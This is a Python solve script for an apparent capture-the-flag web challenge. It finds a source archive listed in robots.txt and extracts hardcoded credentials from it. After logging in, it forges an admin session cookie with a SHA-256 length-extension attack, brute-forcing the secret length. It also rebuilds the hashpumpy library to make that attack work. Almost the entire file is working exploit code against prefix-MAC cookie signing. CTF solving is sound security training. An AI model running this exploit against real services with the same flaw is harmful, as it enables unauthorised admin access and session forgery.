#!/usr/bin/env python3

from __future__ import annotations

import base64
import hashlib
import importlib
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import zipfile
from pathlib import Path
from urllib.parse import urljoin, urlparse

import requests


FLAG_RE = re.compile(r"FLAG\{[^}]+\}")
COOKIE_NAME_RE = re.compile(r'cookieName\s*=\s*"([^"]+)"')
USERNAME_RE = re.compile(r'publicUsername\s*=\s*"([^"]+)"')
PASSWORD_RE = re.compile(r'publicPassword\s*=\s*"([^"]+)"')
HASHPUMPY_VERSION = "1.2"
MIN_SECRET_LENGTH = 1
MAX_SECRET_LENGTH = 64
HASHPUMPY_BOOTSTRAP_ENV = "LEA_HASHPUMPY_BOOTSTRAPPED"


def load_config() -> dict:
    path = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).with_name("config.json")
    with path.open("r", encoding="utf-8") as handle:
        return json.load(handle)


def fetch_source_bundle(session: requests.Session, base_url: str) -> bytes:
    print("[1/7] Requesting robots.txt to discover participant-visible source artifacts.")
    robots_response = session.get(urljoin(base_url, "/robots.txt"), timeout=10)
    robots_response.raise_for_status()
    assert "/src.zip" in robots_response.text

    print("[2/7] Downloading the public integration bundle exposed by the web tier.")
    bundle_response = session.get(urljoin(base_url, "/src.zip"), timeout=10)
    bundle_response.raise_for_status()
    return bundle_response.content


def extract_public_constants(bundle: bytes) -> tuple[str, str, str]:
    with tempfile.TemporaryDirectory() as tmp_dir:
        archive_path = Path(tmp_dir) / "src.zip"
        archive_path.write_bytes(bundle)
        with zipfile.ZipFile(archive_path, "r") as archive:
            archive.extractall(tmp_dir)

        server_dir = Path(tmp_dir) / "src" / "server"
        combined_source = "\n".join(
            path.read_text(encoding="utf-8")
            for path in sorted(server_dir.rglob("*.go"))
        )
        cookie_name = COOKIE_NAME_RE.search(combined_source)
        username = USERNAME_RE.search(combined_source)
        password = PASSWORD_RE.search(combined_source)
        assert cookie_name is not None
        assert username is not None
        assert password is not None
        return cookie_name.group(1), username.group(1), password.group(1)


def hashpumpy_self_test(module: object) -> bool:
    key = b"KEY" * 4
    original_message = b"ORIG" * 4
    data_to_add = b"&admin=1"
    original_digest = hashlib.sha256(key + original_message).hexdigest()
    try:
        forged_digest, forged_message = module.hashpump(
            original_digest,
            original_message,
            data_to_add,
            len(key),
        )
    except SystemError as exc:
        if "PY_SSIZE_T_CLEAN" in str(exc):
            return False
        raise
    return hashlib.sha256(key + forged_message).hexdigest() == forged_digest


def install_patched_hashpumpy() -> None:
    with tempfile.TemporaryDirectory() as tmp_dir:
        work_dir = Path(tmp_dir)
        download_dir = work_dir / "download"
        source_root = work_dir / "source"
        download_dir.mkdir()
        source_root.mkdir()

        subprocess.run(
            [
                sys.executable,
                "-m",
                "pip",
                "download",
                "--no-deps",
                "--no-binary",
                ":all:",
                f"hashpumpy=={HASHPUMPY_VERSION}",
                "-d",
                str(download_dir),
            ],
            check=True,
            stdout=subprocess.DEVNULL,
        )

        archive_path = next(download_dir.glob("hashpumpy-*.tar.gz"))
        shutil.unpack_archive(str(archive_path), str(source_root))
        package_dir = next(path for path in source_root.iterdir() if path.is_dir())

        cpp_path = package_dir / "hashpumpy.cpp"
        cpp_source = cpp_path.read_text(encoding="utf-8")
        if "#define PY_SSIZE_T_CLEAN" not in cpp_source:
            cpp_source = cpp_source.replace(
                "#include <Python.h>",
                "#define PY_SSIZE_T_CLEAN\n#include <Python.h>",
                1,
            )
            cpp_path.write_text(cpp_source, encoding="utf-8")

        setup_path = package_dir / "setup.py"
        setup_source = setup_path.read_text(encoding="utf-8")
        if "define_macros" not in setup_source:
            setup_source = setup_source.replace(
                "module1 = Extension('hashpumpy',\n                    sources = glob('*.cpp'),",
                "module1 = Extension('hashpumpy',\n                    define_macros = [('PY_SSIZE_T_CLEAN', None)],\n                    sources = glob('*.cpp'),",
                1,
            )
            setup_path.write_text(setup_source, encoding="utf-8")

        subprocess.run(
            [
                sys.executable,
                "-m",
                "pip",
                "install",
                "--no-deps",
                "--no-cache-dir",
                "--force-reinstall",
                str(package_dir),
            ],
            check=True,
            stdout=subprocess.DEVNULL,
        )


def get_hashpumpy() -> object:
    try:
        import hashpumpy as module
    except ImportError:
        module = None
    else:
        if hashpumpy_self_test(module):
            return module

    print("[bootstrap] Rebuilding hashpumpy from PyPI source for Python 3.12 compatibility.")
    install_patched_hashpumpy()
    if os.environ.get(HASHPUMPY_BOOTSTRAP_ENV) != "1":
        os.environ[HASHPUMPY_BOOTSTRAP_ENV] = "1"
        os.execv(sys.executable, [sys.executable, *sys.argv])

    importlib.invalidate_caches()
    sys.modules.pop("hashpumpy", None)
    import hashpumpy as module
    assert hashpumpy_self_test(module)
    return module


def authenticate(session: requests.Session, base_url: str, username: str, password: str) -> None:
    print("[3/7] Using the public operator desk credentials published by the participant-visible app source.")
    response = session.post(
        urljoin(base_url, "/login"),
        data={"username": username, "password": password},
        timeout=10,
        allow_redirects=False,
    )
    assert response.status_code in {302, 303}


def extract_cookie(session: requests.Session, cookie_name: str) -> str:
    for cookie in session.cookies:
        if cookie.name == cookie_name:
            return cookie.value
    raise AssertionError(f"cookie not issued: {cookie_name}")


def b64url_decode(data: str) -> bytes:
    padding = "=" * (-len(data) % 4)
    return base64.urlsafe_b64decode(data + padding)


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode("ascii").rstrip("=")


def forge_cookie(hashpumpy_module: object, cookie_value: str, secret_length: int) -> str:
    encoded_message, digest_hex = cookie_value.split(".", 1)
    original_message = b64url_decode(encoded_message)
    forged_digest, forged_message = hashpumpy_module.hashpump(
        digest_hex,
        original_message,
        b"&admin=1",
        secret_length,
    )
    return f"{b64url_encode(forged_message)}.{forged_digest}"


def install_forged_cookie(session: requests.Session, base_url: str, cookie_name: str, cookie_value: str) -> None:
    parsed = urlparse(base_url)
    session.cookies.set(cookie_name, cookie_value, domain=parsed.hostname, path="/")


def request_admin(session: requests.Session, base_url: str) -> str | None:
    response = session.get(urljoin(base_url, "/admin"), timeout=10, allow_redirects=False)
    if response.status_code in {302, 303, 403}:
        return None
    response.raise_for_status()
    match = FLAG_RE.search(response.text)
    return match.group(0) if match is not None else None


def guess_secret_length(
    session: requests.Session,
    base_url: str,
    cookie_name: str,
    issued_cookie: str,
) -> tuple[str, int]:
    hashpumpy_module = get_hashpumpy()
    print("[5/7] Reusing the public source code to derive the cookie format and guess the SHA-256 prefix-MAC secret length.")
    print("[6/7] Replaying forged cookies until the restricted maintenance digest accepts one.")
    for secret_length in range(MIN_SECRET_LENGTH, MAX_SECRET_LENGTH + 1):
        forged_cookie = forge_cookie(hashpumpy_module, issued_cookie, secret_length)
        install_forged_cookie(session, base_url, cookie_name, forged_cookie)
        flag = request_admin(session, base_url)
        if flag is not None:
            return flag, secret_length
    raise AssertionError("unable to forge an admin cookie with tested secret lengths")


def main() -> int:
    config = load_config()
    base_url = config["base_url"]

    try:
        with requests.Session() as session:
            bundle = fetch_source_bundle(session, base_url)
            cookie_name, username, password = extract_public_constants(bundle)

            print("[4/7] Signing in to obtain a legitimate low-privilege cookie from the live service.")
            authenticate(session, base_url, username, password)

            issued_cookie = extract_cookie(session, cookie_name)
            flag, secret_length = guess_secret_length(session, base_url, cookie_name, issued_cookie)
            print("[7/7] Extracted the maintenance annotation exposed only to forged admin sessions.")
            print(f"guessed secret length: {secret_length}")
            print(flag)
            return 0
    except (AssertionError, KeyError, OSError, requests.RequestException, ValueError, zipfile.BadZipFile) as exc:
        print(exc, file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
